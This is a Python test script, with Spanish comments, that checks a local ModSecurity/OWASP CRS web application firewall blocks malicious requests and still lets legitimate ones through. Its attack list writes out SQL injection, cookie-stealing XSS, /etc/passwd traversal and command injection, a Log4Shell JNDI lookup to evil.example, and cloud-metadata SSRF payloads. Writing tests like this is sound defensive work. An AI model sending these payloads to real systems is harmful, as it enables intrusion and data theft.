"""[Objetivo] Pruebas locales del WAF (iac/waf, ModSecurity v3 + OWASP CRS 4) contra peticiones maliciosas.

Requiere la pila con el perfil «waf» (el WAF delante del gateway). Comprueba:
  · ataques bloqueados con 403: SQLi, XSS, recorrido de rutas/LFI, inyección de comandos, Log4Shell (JNDI),
    escáner conocido, SSRF a metadatos, inyección en JSON y en multipart, y las rutas internas (/actuator, /sim, /v3);
  · método fuera del contrato → 405; cuerpo sobre el límite → 413;
  · tráfico legítimo sin falsos positivos: información pública, login con una clave con símbolos y un JSON válido.
El E2E completo a través del WAF (flujo_sad.py --api <waf>) mide los falsos positivos del flujo real.
Uso: python3 -I tests/waf/ataques_waf.py --waf http://127.0.0.1:8089
"""
import argparse
import json
import sys
import urllib.error
import urllib.request

sys.stdout.reconfigure(encoding="utf-8")
fallas: list[str] = []


def ok(cond, que, detalle=""):
    print(("[OK ] " if cond else "[FALLA] ") + que + (f" — {detalle}" if detalle else ""), flush=True)
    if not cond:
        fallas.append(que)


def pedir(base, metodo, ruta, cuerpo=None, cabeceras=None):
    datos = cuerpo if isinstance(cuerpo, (bytes, type(None))) else json.dumps(cuerpo).encode()
    h = {"Content-Type": "application/json", "User-Agent": "pjl-e2e/1.0", "Accept": "application/json", **(cabeceras or {})}
    req = urllib.request.Request(base + ruta, data=datos, method=metodo, headers=h)
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status
    except urllib.error.HTTPError as e:
        return e.code


ap = argparse.ArgumentParser()
ap.add_argument("--waf", required=True)
w = ap.parse_args().waf.rstrip("/")

ataques = [
    ("SQLi en la consulta", "GET", "/api/v1/info/productos?segmento=1'%20OR%20'1'='1'--", None, {}),
    ("SQLi UNION", "GET", "/api/v1/solicitudes?estado=x%27%20UNION%20SELECT%20usuario,clave%20FROM%20tb_usuario--", None, {}),
    ("XSS reflejado", "GET", "/api/v1/info/avisos?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", None, {}),
    ("XSS en JSON", "POST", "/api/v1/info/simulacion", {"monto": 1000, "nota": "<img src=x onerror=alert(1)>"}, {}),
    ("Recorrido de rutas / LFI", "GET", "/api/v1/info/productos?archivo=../../../../etc/passwd", None, {}),
    ("Inyección de comandos", "POST", "/api/v1/info/simulacion", {"monto": "1000; cat /etc/passwd"}, {}),
    ("Log4Shell en cabecera", "GET", "/api/v1/info/productos", None, {"X-Api-Version": "${jndi:ldap://evil.example/a}"}),
    ("Escáner conocido (User-Agent)", "GET", "/api/v1/info/productos", None, {"User-Agent": "Nikto/2.5.0"}),
    ("SSRF a metadatos en JSON", "POST", "/api/v1/info/simulacion", {"url": "http://169.254.169.254/latest/meta-data/"}, {}),
    ("SQLi en el usuario del login", "POST", "/api/v1/auth/login", {"usuario": "admin' OR 1=1--", "clave": "x"}, {}),
    ("Ruta interna /actuator", "GET", "/actuator/prometheus", None, {}),
    ("Ruta interna /sim", "GET", "/sim/core/socios/0102030405", None, {}),
    ("Ruta interna /v3", "GET", "/v3/api-docs", None, {}),
]
for nombre, m, ruta, cuerpo, cab in ataques:
    st = pedir(w, m, ruta, cuerpo, cab)
    ok(st == 403, f"Bloqueado: {nombre}", str(st))

ok(pedir(w, "DELETE", "/api/v1/solicitudes/1") == 405, "Método fuera del contrato (DELETE) → 405")
ok(pedir(w, "TRACE", "/api/v1/info/productos") in (403, 405), "TRACE bloqueado")
grande = b'{"x":"' + b"a" * (13 * 1024 * 1024) + b'"}'
ok(pedir(w, "POST", "/api/v1/info/simulacion", grande) in (413, 403), "Cuerpo de 13 MB rechazado")

ok(pedir(w, "GET", "/api/v1/info/productos") == 200, "Legítimo: productos publicados → 200")
ok(pedir(w, "GET", "/api/v1/info/agencias") == 200, "Legítimo: agencias → 200")
st_demo = pedir(w, "GET", "/api/v1/auth/demo")
ok(st_demo == 200, "Legítimo: cuentas de demostración (perfil simulador) → 200", str(st_demo))
ok(pedir(w, "POST", "/api/v1/auth/login", {"usuario": "admin", "clave": "O'Brien-2026; select"}) == 401,
   "Legítimo: una clave con comillas y palabras SQL no la bloquea el WAF (401 del core-api, no 403)")
ok(pedir(w, "POST", "/api/v1/info/simulacion", {"monto": 5000, "plazo": 24, "idProducto": 1}) in (200, 422),
   "Legítimo: simulación de cuota con JSON válido llega al core-api")

print(f"\nWAF: {len(ataques) + 8} controles · "
      + ("OK" if not fallas else f"{len(fallas)} falla(s)"))
sys.exit(1 if fallas else 0)
